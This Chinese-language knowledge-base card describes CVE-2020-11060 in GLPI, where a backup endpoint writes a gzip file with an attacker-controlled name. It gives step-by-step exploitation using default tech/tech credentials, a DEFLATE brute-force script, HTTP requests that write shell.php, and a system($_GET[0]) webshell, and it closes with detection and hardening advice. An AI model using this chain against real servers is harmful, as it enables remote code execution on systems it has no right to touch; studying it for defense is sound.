---
id: web-php-rce-glpi-backup-comment-gzip-deflate-block-polyglot-webshell
title: GLPI 0.85-9.4.5 备份把可控 comment 经 gzip 落成 .php：爆破 DEFLATE 动态块内嵌 <?=/* 与存储块明文 webshell 的 PHP-gzip 多语言文件（CVE-2020-11060）
type: scenario
domain: web
path: web/php/rce
technique: glpi-backup-gzip-deflate-dynamic-stored-block-polyglot
tags:
- php
- glpi
- backup
- arbitrary-file-write
- gzip
- deflate
- stored-block
- polyglot
- webshell
- rce
- cve-2020-11060
cve:
- CVE-2020-11060
severity: high
confidence: high
affected_versions: 0.85-9.4.5
status: verified
created: '2026-11-22'
updated: '2026-12-09'
verification:
  verified_by: verifier-V1011
  verified_at: '2026-12-09T22:24:33+08:00'
  notes: 已对照原文核对：DEFLATE 动态块输出中爆破出 <?=/* + 后续未压缩存储块放 */system($_GET[0]);echo `ls`;/* 的工艺、单次备份写 shell.php、offsettable=312、glpi_wifinetworks.comment(TEXT)、utf8mb3 仅 BMP、XSS 过滤器把 < 编码为 &lt;、随机填充 16190-16500 与 seq 字符集，均与原文 Final PoC 一致；受影响版本 0.85-9.4.5 与 9.4.6 修复与原文 Affected versions 一致；图片 06 已见 shell.php?0=cat /etc/issue 先输出 gzip 垃圾后执行并回显目录。dedup 与既有 CRC32/ISIZE 尾部伪造卡 verdict likely_duplicate（trigram 0.24），但二者为同 CVE 同触发/sink 下的不同 payload 工艺（单流动态/存储块爆破 vs 两次备份 CRC 尾部伪造），按不同载荷独立成卡，卡内变体与关联已互引并说明区别，独立成立。路径 web/php/rce 合法、无来源字段。未验证点：爆破脚本 BEGINNING_* 为占位骨架，需按目标实际表结构/日期重建；原文在真实 GLPI 上已端到端复现。
url: /docs/web/php/rce/web-php-rce-glpi-backup-comment-gzip-deflate-block-polyglot-webshell/
draft: false
kb_aliases:
- GLPI 备份 gzip polyglot getshell
- GLPI comment 存储块 webshell
- DEFLATE 动态块内嵌 PHP 短标签
- gzip 存储块放 PHP 代码
- CVE-2020-11060
---

## 一句话结论

GLPI 0.85–9.4.5 的 `front/backup.php` 在 SQL 备份模式下把 `$_GET['fichier']` 直接交给 `gzopen($dumpFile, "a")` 作为导出文件名，无路径与扩展名校验；拥有维护权限（默认 Technician 配置，默认口令 tech/tech）并能增改 WiFi 网络（其 `comment` 为 TEXT）的账号控制被压缩的 dump 文本，通过爆破 DEFLATE 块结构，使同一 gzip 流中出现 `<?=/*`（打开 PHP 并开始块注释，位于动态 Huffman 块输出的压缩字节里）与 `*/system($_GET[0]);echo \`ls\`;/*`（位于随后的未压缩存储块里），一次备份即可把以二进制垃圾开头的 gzip 文件写成可被 PHP 解析执行的 webshell。

## 原理

- **写入原语（任意文件名）**：`front/backup.php` 在 `isset($_GET['dump'])` 时把 `$_GET['fichier']` 赋给导出文件名，随后 `backupMySql()` 用 `gzopen($dumpFile, "a")` 打开该路径写入 gzip 压缩的 SQL dump。参数无过滤、无基准目录限制，可写 `.php` 到 Web 根或任意可写路径。
- **内容原语（可控 dump 文本）**：备份从 `offsettable` 指定的表开始；设为 `312` 时只 dump 最后一张表 `glpi_wifinetworks`，其 `comment` 为 `text`（最大 2¹⁶ 字节），默认 Technician 配置可新增 WiFi 网络条目，从而让 payload 前后只剩少量固定 SQL 文本。
- **过滤限制一**：GLPI 的 XSS 过滤器 `clean_cross_side_scripting_deep()` 在入库前把字符串里的 `<`、`>` 替换成 `&lt;`、`&gt;`，因此不能在明文（未压缩块）中直接写 PHP 开标签。
- **过滤限制二**：`comment` 列为 `utf8`（utf8mb3），MySQL 无法保存 4 字节 UTF-8 字符，PNG-IDAT 式"固定 Huffman 块 + 任意字节"的旧 payload 因此不可用；输入只能取 BMP（≤0xFFFF 码位）字符，常见 3 字节 UTF-8 字符首字节重复度高，压缩器会倾向 Huffman 而不是存储块。
- **绕过思路（块类型）**：DEFLATE 流由若干块组成，块类型 00 为未压缩（stored，LEN/NLEN 头后原样输出输入字节），01/10 为固定/动态 Huffman；压缩器按"哪种更短"选择块类型。攻击者在 comment 中前置大量填充并爆破，使第一块为动态 Huffman 块且其压缩输出中恰好出现 `<?=/*`，随后一块为存储块、原样包含 `*/system($_GET[0]);echo \`ls\`;/*` 与后续填充。
- **为什么能执行**：PHP 解析文件时忽略 PHP 标签外的所有二进制垃圾，遇到 `<?=` 短 echo 标签（PHP 5.4+ 恒可用，不依赖 short_open_tag）后进入 PHP 模式，紧随的 `/*` 开启块注释吞掉动态块剩余字节，直到存储块数据开头的 `*/` 结束注释；随后 `system($_GET[0]);echo \`ls\`;` 执行，再以 `/*` 重新开注释吞掉后续 SQL 与 gzip 尾部。未闭合的块注释只产生警告而非致命错误。
- **代价**：脚本用 zlib 的 `compress()`（与 PHP `gzwrite` 的块划分一致）对"固定表结构前缀 + 随机 BMP 填充 + 含 webshell 的记录尾部"做暴力搜索，检查输出同时包含 `php system` 与 `<?=/*`；原文需在多台服务器上计算一夜，属于可复现但昂贵的构造。
- **CSRF 放大面**：`backup.php?dump=dump&xmlnow=xmlnow` 为 GET 且无额外校验，可被 CSRF 触发；若 `allow_url_fopen` 开启还可把 dump 写到 `ftp://` 等远端。无账号路径（利用失败登录写入 `glpi_events` 再 CSRF）原文留作练习、未验证。

## 触发条件

- GLPI 0.85–9.4.5（原文明确：2014 年 0.85 引入 gzip 备份后该链生效，9.4.6 删除备份功能修复）。
- 拥有 `Maintenance` 权限（备份所需）与 WiFi 网络增改权限的账号；默认 `Technician` 配置和默认 `tech:tech` 账号即满足。
- Web 目录对 PHP 进程可写，且知道（或通过 Cookie 路径哈希等泄露得到）可执行目录路径。
- 目标无其他已保存 WiFi 网络（否则需按现有记录重新生成 payload，或先删除记录后恢复）。

## 利用步骤

1. 用 Technician 账号登录，确认可访问 Maintenance 的 SQL Dump 与 WiFi 网络新增。
2. 新建 WiFi 网络记录：`Name=PoC`、`ESSID=RCE`，`comment` 先留普通内容；记下记录 id 与 `date_mod`/`date_creation`（dump 文本会包含它们，爆破脚本的尾部字符串必须与之完全一致）。
3. 用 zlib 压缩"`### Dump table glpi_wifinetworks ... INSERT ... ('1','0','0','PoC','RCE','ad-hoc','` + 随机填充 + `</comment 后的固定尾部>`"的完整文本，迭代填充长度（约 16190–16500 字符）与随机内容，直到输出同时包含 `<?=/*`（来自动态 Huffman 块的压缩字节）与明文的 webshell 段（来自存储块）。
4. 把命中结果的填充部分作为 `comment` 值写入 WiFi 记录（此时 XSS 过滤器只影响 `<`/`>`，payload 中的 `<` 只出现在压缩后的字节里，故不受影响）。
5. 触发备份并直接写到 Web 目录：
   `GET /glpi/front/backup.php?dump=dump&offsettable=312&fichier=/var/www/html/shell.php`
6. 访问 `http://target/shell.php?0=cat%20/etc/issue`，页面先输出 gzip 二进制垃圾，随后执行命令并回显（原文演示 `cat /etc/issue` 与目录列表）。

## PoC

```python
#!/usr/bin/env python3
# 原文脚本思路：BEGINNING_DYNAMIC_BLOCK 为固定表结构前缀 + INSERT 前缀；
# BEGINNING_STORED_BLOCK 为 "填充 + */system($_GET[0]);echo `ls`;/* + 日期尾部"。
from zlib import compress
import random

seq = list(range(40, 60)) + list(range(63, 92)) + list(range(93, 127))  # 去掉会被转义/编码的字符

def gen(n):
    return b"".join(chr(random.choice(seq)).encode("utf8", "surrogatepass") for _ in range(n))

while True:
    for i in range(16190, 16500):
        to_compress = BEGINNING_DYNAMIC_BLOCK + gen(i) + BEGINNING_STORED_BLOCK
        compressed = compress(to_compress)   # 与 PHP gzwrite 相同的块划分
        if b"php system" in compressed and b"<?=/*" in compressed:
            print(compressed)
            print(to_compress)
```

```http
# 单次备份写入 webshell（"a" 追加模式；fichier 需为可执行目录下的 .php）
GET /glpi/front/backup.php?dump=dump&offsettable=312&fichier=/var/www/html/shell.php HTTP/1.1
Cookie: <GLPI Technician 会话>

# 访问（先输出 gzip 垃圾，随后执行命令）
GET /shell.php?0=cat%20/etc/issue HTTP/1.1
```

## 变体与关联

- **同一 CVE 的另一构造**：[[web-php-rce-glpi-backup-fichier-gzip-crc-webshell]] 用两次备份追加 + 伪造 gzip 尾部 CRC32/ISIZE 字节凑出 `<?=/*`，再让第二个 gzip 流的存储块携带 webshell；与本卡的"单流动态块/存储块爆破"是同一漏洞链的不同 payload 包装（触发条件与 sink 相同）。
- **通用思路**：任何把攻击者可控文本经 gzip 压缩后写入 PHP 可解析文件的场景（备份、日志轮转、导出、缓存），都可评估块类型/边界爆破或尾部 CRC 伪造，使压缩输出中出现可执行片段；限制条件是输入字符集（如 utf8mb3）与压缩器块划分（PHP gzwrite 与 gzip CLI 可能不同）。
- **路径来源**：GLPI 会话 Cookie 名为 `glpi_md5(realpath(GLPI_ROOT))`，可反推 webroot（见本 worker 同篇另一卡），解决手工利用必须知道 Web 根的问题。

## 检测与防御

- **检测（请求）**：`front/backup.php` 的 `fichier` 含 `/`、`../` 或 `.php` 后缀；`offsettable` 固定为最后一表且伴随 WiFi 记录大字段写入；同一账号短时多次备份。
- **检测（文件）**：Web 目录出现以 gzip magic `1f 8b` 开头、扩展名为 `.php` 的文件；文件内出现 `<?=/*`、`*/system(`、`*/eval(` 等特征；对新增 `.php` 的首次访问带可疑 `?0=` 参数。
- **防御**：升级到 9.4.6+（备份功能已删除）；如保留备份功能，`fichier` 必须白名单化并固定在非 Web 目录、禁止 `.php` 等可执行后缀；备份目录禁止 PHP 解析并移出 Web 根；对 `glpi_wifinetworks.comment` 等长文本字段做入库审计；最小化 Maintenance 与 WiFi 管理权限，修改默认 tech/tech 口令；监控 Web 目录新增 gzip 文件。
